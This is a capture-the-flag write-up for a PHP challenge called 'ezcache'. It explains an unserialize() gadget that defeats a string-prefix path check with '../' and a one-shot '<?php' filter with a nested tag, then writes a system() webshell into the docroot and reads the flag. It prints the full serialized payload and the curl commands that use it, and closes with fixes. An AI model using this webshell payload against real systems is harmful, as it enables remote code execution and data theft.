# ezcache — writeup

## 0. TL;DR

```bash
python3 exploit/solve.py --url http://127.0.0.1:8080
# or by hand:
# 1. unserialize a Cache object whose `file` escapes the cache dir
# 2. its `data` is a webshell whose `<?php` tag survives a one-shot strip
# 3. request /shell.php?0=cat /flag
```

## 1. Reading the app

`src/index.php` only has one interesting line:

```php
$cache = @unserialize(base64_decode((string)$_GET['data'], true));
```

An attacker-controlled `unserialize()` with no `allowed_classes` is the whole
challenge: everything the gadget does is attacker controlled.

`src/lib/Cache.php` is the only class in the code base, so it is the gadget:

```php
private $dir = CACHE_DIR;          // '/var/www/html/cache/'

public function __destruct()
{
    if ($this->file === '') {
        return;
    }

    // 1) entries may only be written inside the cache directory
    if (strpos($this->file, $this->dir) !== 0) {
        return;
    }

    // 2) stored bytes must never contain an opening PHP tag
    $data = preg_replace('/<\?php/i', '', (string)$this->data, 1);

    @file_put_contents($this->file, $data);
}
```

`__destruct()` runs at the end of the request even though `index.php` never
calls a method on the object.

## 2. Bug 1 — prefix check is not a path check

`strpos($file, $dir) === 0` only proves that the *string* starts with
`/var/www/html/cache/`. It says nothing about where the path resolves:

```
/var/www/html/cache/../shell.php
^^^^^^^^^^^^^^^^^^^^
starts with the cache dir  ->  check passes
                      ^^^^^^^^
resolves to /var/www/html/shell.php  ->  inside the Apache docroot
```

`file_put_contents()` performs no canonicalisation, and Apache happily serves
`/shell.php`, so this is an arbitrary file write inside the webroot.

The app runs as `www-data`, which owns the docroot (`Dockerfile`:
`chown -R www-data:www-data /var/www/html`), so the write succeeds.

## 3. Bug 2 — one-shot filter on a recursive language

`preg_replace('/<\?php/i', '', $data, 1)` removes **one** opening tag. PHP does
not require the tag to be the first bytes of the file, so nesting the tag makes
the replacement produce a fresh, valid tag:

```
input : <?php<?php system($_GET['0']);?>
match : ^^^^^  (the first 5 bytes)
output: <?php system($_GET['0']);?>
```

With `limit = -1` (or `str_replace`, which also replaces every occurrence)
this payload would collapse to ` system($_GET['0']);?>` and stay inert — the
`1` in the fourth argument is the bug.

Note: `<?=` short tags are off in the image (`short_open_tag=Off`, default for
`php:8.1-apache`), and `<?PHP` is caught by the `/i` flag, so nesting is the
intended bypass.

## 4. Building the payload

PHP serialization of the gadget, with the two public properties:

| property | value | length (bytes) |
| --- | --- | --- |
| `file` | `/var/www/html/cache/../shell.php` | 32 |
| `data` | `<?php<?php system($_GET['0']);?>` | 32 |

```php
O:5:"Cache":2:{s:4:"file";s:32:"/var/www/html/cache/../shell.php";s:4:"data";s:32:"<?php<?php system($_GET['0']);?>";}
```

`private $dir` is not in the payload; PHP fills it from the class default
(`CACHE_DIR`), which is exactly the value the check compares against.

Base64 it and send:

```bash
PAYLOAD=$(printf '%s' 'O:5:"Cache":2:{s:4:"file";s:32:"/var/www/html/cache/../shell.php";s:4:"data";s:32:"<?php<?php system($_GET['"'"'0'"'"']);?>";}' | base64 -w0)
curl -s "http://TARGET/?data=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAYLOAD")"
# Cache warmed.
curl -s "http://TARGET/shell.php?0=cat%20/flag"
```

`exploit/solve.py` builds the payload with correct byte lengths and runs both
requests.

## 5. Getting the flag

The container entrypoint writes the per-team dynamic flag to `/flag`:

```sh
printf '%s\n' "$GZCTF_FLAG" > /flag
chmod 0444 /flag
```

`0444` is world readable, so `www-data` can read it after RCE:

```
$ curl -s "http://TARGET/shell.php?0=cat%20/flag"
flag{...}
```

No privilege escalation is involved — the challenge is purely about the two
audit findings (path prefix check, non-recursive sanitisation).

## 6. Fixes (for reference)

```php
// 1) resolve first, then compare with a trailing separator
$real = realpath(dirname($this->file));
if ($real === false || strpos($real . '/', $this->dir) !== 0) {
    return;
}

// 2) never write PHP at all, or reject instead of "sanitising"
if (preg_match('/<\?/i', (string)$this->data)) {
    return;
}
file_put_contents($this->file, $this->data, LOCK_EX);
```

Better: do not `unserialize()` request data; use `json_decode()` plus an
explicit `allowed_classes => false`, and store cache entries outside the
docroot.